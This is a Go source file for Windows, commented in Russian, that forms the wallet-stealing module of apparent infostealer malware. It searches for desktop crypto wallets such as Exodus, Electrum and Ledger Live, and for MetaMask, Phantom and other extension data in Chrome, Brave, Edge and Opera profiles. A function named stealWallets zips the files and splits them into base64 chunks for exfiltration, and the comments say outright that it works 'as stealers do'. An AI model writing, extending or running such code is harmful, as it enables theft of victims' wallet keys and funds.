//go:build windows

package agent

// Кошельки: кошельки, расширения браузеров и файлы конфигов (MetaMask/Phantom/Exodus и пр.).
// Файлы собираются в zip частями, как стилеры. Отдельно — сводка путей для отчёта.

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"time"
)

// кошелёк: каталоги относительно профиля/локального.
type walletDir struct {
	Name string
	Rel  []string // откуда пришёл каждый файл
}

func walletTargets() []walletDir {
	app := os.Getenv("APPDATA")
	local := os.Getenv("LOCALAPPDATA")
	var list []walletDir
	add := func(name, base string, subs ...string) {
		if base == "" {
			return
		}
		paths := make([]string, 0, len(subs))
		for _, s := range subs {
			paths = append(paths, filepath.Join(base, s))
		}
		list = append(list, walletDir{Name: name, Rel: paths})
	}
	if app != "" {
		add("Exodus", app, "Exodus")
		add("Electrum", app, "Electrum", "Electrum-LTC", "Electrum-BTC")
		add("Coinomi", os.Getenv("LOCALAPPDATA"), "Coinomi")
	}
	if local != "" {
		add("LedgerLive", local, "Ledger Live")
		add("Atomic", local, "Programs", "atomic")
	}
	// расширения браузеров: ID-каталоги
	ext := map[string][]string{
		"MetaMask": {"nkbihfbeogaeaoehlefnkodbefgpgknn"}, "Phantom": {"bfnaelmomeimhlpmgjnjophhpkkoljpa"},
		"TronLink": {"ibnejdfjmmkpcnlpebklmnkoeoihofec"}, "Binance": {"fhbohimaelbohpmdpfaicmdqflnkid"},
		"Trust": {"egjidjbpglichdcondbcbdnbeeppgdph"}, "Keplr": {"dmkamcknogkgcdfhhbddcghachkejeap"},
		"Aptos": {"ejjladinnckdgjemegbmmahhpcagbdfh"},
	}
	roots := []string{filepath.Join(app, "Google", "Chrome", "User Data"), filepath.Join(app, "BraveSoftware", "Brave-Browser", "User Data"),
		filepath.Join(app, "Microsoft", "Edge", "User Data"), filepath.Join(app, "Opera Software", "Opera Stable")}
	for extName, ids := range ext {
		var rels []string
		for _, root := range roots {
			for _, id := range ids {
				rels = append(rels, filepath.Join(root, "Default", "Local Extension Settings", id))
				rels = append(rels, filepath.Join(root, "Default", "IndexedDB"))
			}
		}
		list = append(list, walletDir{Name: extName, Rel: rels})
	}
	return list
}

// maxPerWallet — потолок на кошелёк (большие базы LevelDB).
const maxPerWallet = 20 << 20

type walletEntry struct {
	Wallet string `json:"wallet"`
	Path   string `json:"path"`
	Size   int64  `json:"size"`
}

// walletFiles — отбор файлов (ограничивая объём на кошелёк).
func walletFiles() []walletEntry {
	var out []walletEntry
	for _, w := range walletTargets() {
		var total int64
		for _, root := range w.Rel {
			if total > maxPerWallet {
				break
			}
			_ = filepath.Walk(root, func(p string, fi os.FileInfo, err error) error {
				if err != nil || fi == nil || fi.IsDir() || total > maxPerWallet {
					return nil
				}
				switch {
				case strings.HasSuffix(p, ".log"), strings.HasSuffix(p, ".tmp"),
					strings.HasSuffix(p, "LOCK"), strings.HasSuffix(p, "CURRENT"):
					return nil
				case fi.Size() > 8<<20:
					return nil
				}
				total += fi.Size()
				out = append(out, walletEntry{Wallet: w.Name, Path: p, Size: fi.Size()})
				return nil
			})
		}
	}
	return out
}

// zipFiles — zip с относительными путями вида wallet/….
func zipFiles(entries []walletEntry) ([]byte, error) {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	now := time.Now()
	for _, e := range entries {
		raw, err := os.ReadFile(e.Path)
		if err != nil {
			continue
		}
		name := e.Wallet + "/" + filepath.Base(filepath.Dir(e.Path)) + "/" + filepath.Base(e.Path)
		w, err := zw.CreateHeader(&zip.FileHeader{Name: filepath.ToSlash(name), Method: zip.Deflate, Modified: now})
		if err != nil {
			continue
		}
		_, _ = w.Write(raw)
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

// wallets — сбор кошельков: zip частями + отчёт по путям.
func stealWallets() ([]string, error) {
	entries := walletFiles()
	if len(entries) == 0 {
		return nil, errNoWallets
	}
	data, err := zipFiles(entries)
	if err != nil {
		return nil, err
	}
	counts := map[string]int{}
	for _, e := range entries {
		counts[e.Wallet]++
	}
	const part = 4 << 20
	meta, _ := json.Marshal(map[string]any{"name": "wallets.zip", "counts": counts, "files": len(entries), "size": len(data)})
	parts := []string{string(meta)}
	for i := 0; i < len(data); i += part {
		end := i + part
		if end > len(data) {
			end = len(data)
		}
		parts = append(parts, base64.StdEncoding.EncodeToString(data[i:end]))
	}
	return parts, nil
}

var errNoWallets = errors.New("кошельки не найдены")
